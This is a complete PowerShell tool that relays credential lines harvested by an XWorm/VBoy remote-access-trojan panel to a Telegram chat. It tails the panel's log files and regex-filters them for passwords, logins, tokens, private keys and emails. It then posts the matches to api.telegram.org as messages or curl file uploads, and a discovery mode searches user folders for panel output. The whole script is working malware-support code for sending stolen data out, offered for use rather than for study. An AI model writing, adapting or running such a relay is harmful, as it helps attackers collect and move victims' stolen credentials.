#Requires -Version 5.1
<#
    XWorm-TG-Forwarder.ps1
    Relays credential lines written by an XWorm / VBoy panel to a Telegram chat.

    Modes:
      (default)  run the forwarder
      -SelfTest  verify bot + chat, then exit
      -Discover  scan for likely panel output folders, then exit

    Examples:
      .\XWorm-TG-Forwarder.ps1 -ConfigPath .\forwarder.config.json
      .\XWorm-TG-Forwarder.ps1 -SelfTest -Token 123:AAH -ChatId 12345
      .\XWorm-TG-Forwarder.ps1 -Discover
      .\XWorm-TG-Forwarder.ps1 -WatchPath C:\XWorm\Logs -DryRun -NoBanner
#>
[CmdletBinding()]
param(
    [string]$Token,
    [string]$ChatId,
    [string[]]$WatchPath,
    [string]$ConfigPath,
    [ValidateSet('Creds','All')][string]$Preset = 'Creds',
    [string]$FilterRegex,
    [int]$IntervalSec = 10,
    [int]$FlushSec = 8,
    [int]$MaxMsgPerMin = 18,
    [int]$MaxBatchChars = 3400,
    [string]$StateDir,
    [string]$LogPath,
    [switch]$AsFile,
    [switch]$DryRun,
    [switch]$SelfTest,
    [switch]$Discover,
    [switch]$NoBanner
)

$ErrorActionPreference = 'Stop'
Set-StrictMode -Version Latest

# ---------------------------------------------------------------- paths ----
$Root = if ($PSScriptRoot) { $PSScriptRoot } else { (Get-Location).Path }
if (-not $ConfigPath) { $ConfigPath = Join-Path $Root 'forwarder.config.json' }
if (-not $StateDir)   { $StateDir   = Join-Path $Root 'state' }
if (-not $LogPath)    { $LogPath    = Join-Path $Root 'forwarder.log' }
$StateFile = Join-Path $StateDir 'state.json'
$LockFile  = Join-Path $StateDir 'forwarder.lock'
$OutDir    = Join-Path $StateDir 'out'

# --------------------------------------------------------------- logging ---
# Declared before the first Write-Log call; StrictMode requires it.
$script:QuietLog = $false

function Write-Log {
    param([string]$Message, [ValidateSet('INFO','WARN','ERR')][string]$Level = 'INFO')
    $line = '{0} [{1}] {2}' -f (Get-Date -Format 'yyyy-MM-dd HH:mm:ss'), $Level, $Message
    try {
        if ((Test-Path $LogPath) -and (Get-Item $LogPath).Length -gt 5MB) {
            Move-Item $LogPath "$LogPath.1" -Force
        }
        Add-Content -Path $LogPath -Value $line -Encoding UTF8
    } catch { }
    if (-not $script:QuietLog) {
        switch ($Level) {
            'ERR'  { Write-Host $line -ForegroundColor Red }
            'WARN' { Write-Host $line -ForegroundColor Yellow }
            default { Write-Host $line -ForegroundColor DarkGray }
        }
    }
}

# ---------------------------------------------------------------- config ---
$Cfg = [ordered]@{
    Token         = $Token
    ChatId        = $ChatId
    WatchPath     = $WatchPath
    Preset        = $Preset
    FilterRegex   = $FilterRegex
    IntervalSec   = $IntervalSec
    FlushSec      = $FlushSec
    MaxMsgPerMin  = $MaxMsgPerMin
    MaxBatchChars = $MaxBatchChars
    AsFile        = [bool]$AsFile
}

if (Test-Path $ConfigPath) {
    try {
        $json  = Get-Content $ConfigPath -Raw | ConvertFrom-Json
        $names = @($json.PSObject.Properties.Name)
        foreach ($k in @($Cfg.Keys)) {
            if ($PSBoundParameters.ContainsKey($k)) { continue }
            if (($names -contains $k) -and $null -ne $json.$k -and "$($json.$k)" -ne '') {
                $Cfg[$k] = $json.$k
            }
        }
        Write-Log "Config loaded: $ConfigPath"
    } catch { Write-Log "Config unreadable: $($_.Exception.Message)" 'WARN' }
}

$Cfg.Token     = ("$($Cfg.Token)"  -replace '^\s*bot', '').Trim()
$Cfg.ChatId    = ("$($Cfg.ChatId)" -replace '\s', '').Trim()
$Cfg.WatchPath = @($Cfg.WatchPath | Where-Object { $_ })
$Cfg.IntervalSec   = [Math]::Max(2,   [int]$Cfg.IntervalSec)
$Cfg.FlushSec      = [Math]::Max(2,   [int]$Cfg.FlushSec)
$Cfg.MaxMsgPerMin  = [Math]::Max(1,   [Math]::Min(19, [int]$Cfg.MaxMsgPerMin))
$Cfg.MaxBatchChars = [Math]::Max(500, [Math]::Min(3800, [int]$Cfg.MaxBatchChars))

if (-not $Cfg.FilterRegex) {
    $Cfg.FilterRegex = if ($Cfg.Preset -eq 'All') { '.' } else {
        '(?i)(https?://|ftp://|\burl\b|\bhost\b|\buser(name)?\b|\blogin\b|\bpass(word|wd)?\b|\bmail\b|\bssid\b|\btoken\b|bearer|BEGIN [A-Z ]*PRIVATE KEY|\S+@\S+\.\S+)'
    }
}

$HostName = $env:COMPUTERNAME
$script:HasCurl = [bool](Get-Command curl.exe -ErrorAction SilentlyContinue)

# -------------------------------------------------------------- telegram ---
$script:SendTimes = New-Object System.Collections.Queue
$script:Cfg       = $Cfg

function Wait-RateLimit {
    while ($true) {
        $now = Get-Date
        while ($script:SendTimes.Count -gt 0 -and ($now - $script:SendTimes.Peek()).TotalSeconds -ge 60) {
            [void]$script:SendTimes.Dequeue()
        }
        if ($script:SendTimes.Count -lt $script:Cfg.MaxMsgPerMin) { break }
        $wait = 60 - ($now - $script:SendTimes.Peek()).TotalSeconds
        if ($wait -gt 0) { Start-Sleep -Milliseconds ([int]($wait * 1000) + 250) }
    }
    [void]$script:SendTimes.Enqueue((Get-Date))
}

function Invoke-Telegram {
    param([string]$Text, [int]$Attempts = 5)
    if ($DryRun) { Write-Log "DRY >>> $Text"; return $true }

    for ($i = 1; $i -le $Attempts; $i++) {
        Wait-RateLimit
        try {
            $body = @{
                chat_id                  = $script:Cfg.ChatId
                text                     = $Text
                parse_mode               = 'HTML'
                disable_web_page_preview = 'true'
            }
            Invoke-RestMethod -Uri "https://api.telegram.org/bot$($script:Cfg.Token)/sendMessage" `
                -Method Post -Body $body -TimeoutSec 30 | Out-Null
            return $true
        } catch {
            $code = 0; $retryAfter = 0; $desc = $_.Exception.Message
            try {
                $resp = $_.Exception.Response
                if ($resp) { $code = [int]$resp.StatusCode }
                $raw = (New-Object IO.StreamReader($resp.GetResponseStream())).ReadToEnd()
                $j = $raw | ConvertFrom-Json
                if ($j.parameters.retry_after) { $retryAfter = [int]$j.parameters.retry_after }
                if ($j.description) { $desc = $j.description }
            } catch { }

            Write-Log "send failed [$code] $desc (attempt $i/$Attempts)" 'WARN'
            if ($code -eq 400 -or $code -eq 403) { return $false }
            if ($retryAfter -gt 0) { Start-Sleep ($retryAfter + 1) }
            else { Start-Sleep ([Math]::Min(30, [Math]::Pow(2, $i))) }
        }
    }
    return $false
}

function Send-Document {
    param([string]$Path, [string]$Caption)
    if ($DryRun) { Write-Log "DRY doc >>> $Path"; return $true }
    if (-not $script:HasCurl) { return $false }
    Wait-RateLimit
    $out = & curl.exe -s -X POST `
        "https://api.telegram.org/bot$($script:Cfg.Token)/sendDocument" `
        -F "chat_id=$($script:Cfg.ChatId)" `
        -F "caption=$Caption" `
        -F "document=@$Path" 2>&1
    $ok = $false
    try { $ok = [bool]($out | ConvertFrom-Json).ok } catch { $ok = $false }
    if (-not $ok) { Write-Log "document upload failed: $out" 'WARN' }
    return $ok
}

function Send-Batch {
    param([System.Collections.Generic.List[string]]$Lines)
    if ($Lines.Count -eq 0) { return }

    $stamp  = Get-Date -Format 'yyyy-MM-dd HH:mm:ss'
    $header = "<b>$([Text.RegularExpressions.Regex]::Escape($HostName))</b> | $stamp | $($Lines.Count) hit(s)"

    if ($script:Cfg.AsFile -and $script:HasCurl) {
        $file = Join-Path $OutDir ('dump_{0}.txt' -f (Get-Date -Format 'yyyyMMdd_HHmmss_fff'))
        Set-Content -Path $file -Value $Lines -Encoding UTF8
        if (Send-Document -Path $file -Caption $header) { Remove-Item $file -Force -EA 0 }
        return
    }

    $chunk = New-Object System.Collections.Generic.List[string]
    $size  = 0
    foreach ($l in $Lines) {
        if ($size + $l.Length + 1 -gt $script:Cfg.MaxBatchChars -and $chunk.Count -gt 0) {
            [void](Invoke-Telegram -Text ("{0}`n<pre>{1}</pre>" -f $header, ($chunk -join "`n")))
            $chunk.Clear(); $size = 0
        }
        $chunk.Add($l); $size += $l.Length + 1
    }
    if ($chunk.Count -gt 0) {
        [void](Invoke-Telegram -Text ("{0}`n<pre>{1}</pre>" -f $header, ($chunk -join "`n")))
    }
}

# ----------------------------------------------------------------- state ---
function Get-Hash([string]$s) {
    $md5 = [Security.Cryptography.MD5]::Create()
    try {
        $b = $md5.ComputeHash([Text.Encoding]::UTF8.GetBytes($s))
        return ([BitConverter]::ToString($b) -replace '-', '').Substring(0, 20)
    } finally { $md5.Dispose() }
}

$State = @{
    Offsets = @{}
    Seen    = New-Object 'System.Collections.Generic.List[string]'
    SeenIdx = New-Object 'System.Collections.Generic.HashSet[string]'
}

function Import-State {
    if (-not (Test-Path $StateFile)) { return }
    try {
        $j = Get-Content $StateFile -Raw | ConvertFrom-Json
        if ($j.PSObject.Properties.Name -contains 'Offsets' -and $j.Offsets) {
            foreach ($p in $j.Offsets.PSObject.Properties) { $State.Offsets[$p.Name] = [int64]$p.Value }
        }
        if ($j.PSObject.Properties.Name -contains 'Seen') {
            foreach ($h in @($j.Seen)) {
                if ($h -and $State.SeenIdx.Add([string]$h)) { $State.Seen.Add([string]$h) }
            }
        }
        Write-Log "State restored: $($State.Offsets.Count) offset(s), $($State.Seen.Count) hash(es)"
    } catch { Write-Log "State unreadable, starting fresh: $($_.Exception.Message)" 'WARN' }
}

function Export-State {
    try {
        if ($State.Seen.Count -gt 50000) {
            $keep = $State.Seen.GetRange($State.Seen.Count - 40000, 40000)
            $State.Seen = $keep
            $State.SeenIdx = New-Object 'System.Collections.Generic.HashSet[string]'
            foreach ($h in $keep) { [void]$State.SeenIdx.Add($h) }
        }
        @{ Offsets = $State.Offsets; Seen = $State.Seen.ToArray() } |
            ConvertTo-Json -Depth 4 -Compress | Set-Content $StateFile -Encoding UTF8
    } catch { Write-Log "State save failed: $($_.Exception.Message)" 'WARN' }
}

# --------------------------------------------------------------- reading ---
function Read-NewLines {
    param([IO.FileInfo]$File)
    $key = $File.FullName.ToLowerInvariant()
    $off = if ($State.Offsets.ContainsKey($key)) { [int64]$State.Offsets[$key] } else { 0 }
    $len = $File.Length
    if ($len -lt $off) { $off = 0 }
    if ($len -eq $off) { return @() }

    $fs = [IO.File]::Open($File.FullName, 'Open', 'Read', 'ReadWrite')
    try {
        $fs.Position = $off
        $buf  = New-Object byte[] ($len - $off)
        $read = $fs.Read($buf, 0, $buf.Length)
        $text = [Text.Encoding]::UTF8.GetString($buf, 0, $read)
        $nl = $text.LastIndexOf("`n")
        if ($nl -lt 0) { return @() }
        $partial = [Text.Encoding]::UTF8.GetByteCount($text.Substring($nl + 1))
        $State.Offsets[$key] = $off + $read - $partial
        return ($text.Substring(0, $nl) -split "`r?`n")
    } finally { $fs.Dispose() }
}

function Test-Line {
    param([string]$Line)
    $l = $Line.Trim()
    if ($l.Length -lt 4 -or $l.Length -gt 3000) { return $false }
    if ($l -match '^[-=_*~#\s]+$') { return $false }
    if ($script:Cfg.Preset -eq 'All') { return $true }
    return ($l -match $script:Cfg.FilterRegex)
}

function Format-Line([string]$Line) {
    $l = $Line.Trim() -replace '&', '&amp;' -replace '<', '&lt;' -replace '>', '&gt;'
    if ($l.Length -gt 3000) { $l = $l.Substring(0, 3000) + '...' }
    return $l
}

# -------------------------------------------------------------- discover ---
function Invoke-Discover {
    $roots = @($env:APPDATA, $env:LOCALAPPDATA, $env:ProgramData, $env:USERPROFILE,
               (Join-Path $env:USERPROFILE 'Desktop'), (Join-Path $env:USERPROFILE 'Documents')) |
             Where-Object { $_ -and (Test-Path $_) } | Select-Object -Unique

    $hits = New-Object System.Collections.Generic.List[string]
    foreach ($r in $roots) {
        Get-ChildItem $r -Directory -Depth 2 -EA 0 |
            Where-Object { $_.Name -match '(?i)xworm|vboy|hvnc|panel|clients?$' } |
            ForEach-Object {
                $n = @(Get-ChildItem $_.FullName -Recurse -File -Include *.txt,*.log -EA 0).Count
                $hits.Add(('{0}  ({1} txt/log files)' -f $_.FullName, $n))
            }
    }

    Write-Host "`nLikely panel output folders:`n" -ForegroundColor Cyan
    if ($hits.Count -eq 0) { Write-Host "  none found - point WatchPath at your panel's Logs folder manually." }
    else { $hits | Select-Object -Unique | ForEach-Object { Write-Host "  $_" } }
    Write-Host "`nAlso check the builder's own folder (next to XWorm-RAT-V2.1-builder.exe)." -ForegroundColor DarkGray
}

# ------------------------------------------------------------------ main ---
if (-not $NoBanner) {
    Write-Host @"
  __   __ ____                _____ ____
  \ \ / /| __ )  ___  _   _  |_   _/ ___|    credential relay
   \ V / |  _ \ / _ \| | | |   | | \___ \    XWorm / VBoy -> Telegram
    | |  | |_) | (_) | |_| |   | |  ___) |
    |_|  |____/ \___/ \__, |   |_| |____/
                      |___/
"@ -ForegroundColor Cyan
}

if ($Discover) { Invoke-Discover; return }

if (-not $Cfg.Token -or -not $Cfg.ChatId) {
    Write-Host "Missing Token/ChatId. Fill forwarder.config.json or pass -Token and -ChatId." -ForegroundColor Red
    exit 1
}

if ($Cfg.Token -notmatch '^\d{6,}:[\w-]{30,}$') {
    Write-Log "Token does not look like <digits>:<35 chars>. Continuing anyway." 'WARN'
}
if ($Cfg.ChatId -notmatch '^-?\d+$') {
    Write-Log "ChatId '$($Cfg.ChatId)' is not a plain number. Continuing anyway." 'WARN'
}

if ($SelfTest) {
    try {
        $me = Invoke-RestMethod "https://api.telegram.org/bot$($Cfg.Token)/getMe" -TimeoutSec 20
        Write-Host "Bot OK: @$($me.result.username) ($($me.result.id))" -ForegroundColor Green
    } catch {
        Write-Host "Bot auth failed: $($_.Exception.Message)" -ForegroundColor Red
        exit 1
    }
    $ok = Invoke-Telegram -Text "<b>$([Text.RegularExpressions.Regex]::Escape($HostName))</b> | relay self-test - wiring works."
    if ($ok) {
        Write-Host "Message delivered to $($Cfg.ChatId)." -ForegroundColor Green
        exit 0
    }
    Write-Host "Send failed - check ChatId and that you have messaged the bot first." -ForegroundColor Red
    exit 1
}

if ($Cfg.WatchPath.Count -eq 0) {
    Write-Host "No WatchPath configured. Run -Discover, then set WatchPath." -ForegroundColor Red
    exit 1
}
foreach ($p in $Cfg.WatchPath) {
    if (-not (Test-Path $p)) { Write-Log "Source does not exist yet: $p" 'WARN' }
}
if ($Cfg.AsFile -and -not $script:HasCurl) {
    Write-Log "curl.exe not found - falling back to inline messages." 'WARN'
    $Cfg.AsFile = $false
}

foreach ($d in @($StateDir, $OutDir)) {
    if (-not (Test-Path $d)) { New-Item -ItemType Directory -Path $d -Force | Out-Null }
}

# single instance (PID must still be a PowerShell process, else the PID was reused)
if (Test-Path $LockFile) {
    $oldPid = (Get-Content $LockFile -Raw).Trim()
    if ($oldPid -match '^\d+$') {
        $proc = Get-Process -Id ([int]$oldPid) -ErrorAction SilentlyContinue
        if ($proc -and $proc.ProcessName -match '^(powershell|pwsh)$') {
            Write-Host "Already running as PID $oldPid." -ForegroundColor Yellow
            exit 0
        }
    }
    Write-Log "Stale lock from PID $oldPid, taking over." 'WARN'
}
Set-Content $LockFile $PID -Encoding ASCII

Import-State
$Buffer    = New-Object System.Collections.Generic.List[string]
$LastFlush = Get-Date
$LastSave  = Get-Date
$Sent      = 0

Write-Log "Started. pid=$PID host=$HostName sources=$($Cfg.WatchPath.Count) preset=$($Cfg.Preset) dryrun=$([bool]$DryRun)"

try {
    while ($true) {
        foreach ($path in $Cfg.WatchPath) {
            if (-not (Test-Path $path)) { continue }
            $item  = Get-Item $path -EA 0
            $files = if ($item -and $item.PSIsContainer) {
                Get-ChildItem $path -Recurse -File -Include *.txt,*.log -EA 0
            } else { @($item) }

            foreach ($f in $files) {
                try {
                    $newLines = Read-NewLines -File $f
                } catch {
                    Write-Log "read failed $($f.Name): $($_.Exception.Message)" 'WARN'
                    continue
                }
                foreach ($raw in $newLines) {
                    if (-not (Test-Line $raw)) { continue }
                    $h = Get-Hash ("$($f.FullName)|$raw")
                    if (-not $State.SeenIdx.Add($h)) { continue }
                    $State.Seen.Add($h)
                    $Buffer.Add((Format-Line $raw))
                }
            }
        }

        $size = 0
        foreach ($b in $Buffer) { $size += $b.Length + 1 }

        $due = ((Get-Date) - $LastFlush).TotalSeconds -ge $Cfg.FlushSec
        if ($Buffer.Count -gt 0 -and ($due -or $size -ge $Cfg.MaxBatchChars)) {
            $n = $Buffer.Count
            Send-Batch -Lines $Buffer
            $Sent += $n
            $Buffer.Clear()
            $LastFlush = Get-Date
            Write-Log "Relayed $n line(s), total $Sent"
            Export-State
            $LastSave = Get-Date
        }

        if (((Get-Date) - $LastSave).TotalSeconds -ge 60) { Export-State; $LastSave = Get-Date }
        Start-Sleep -Seconds $Cfg.IntervalSec
    }
}
finally {
    if ($Buffer.Count -gt 0) { Send-Batch -Lines $Buffer }
    Export-State
    Remove-Item $LockFile -Force -EA 0
    Write-Log "Stopped. $Sent line(s) relayed."
}
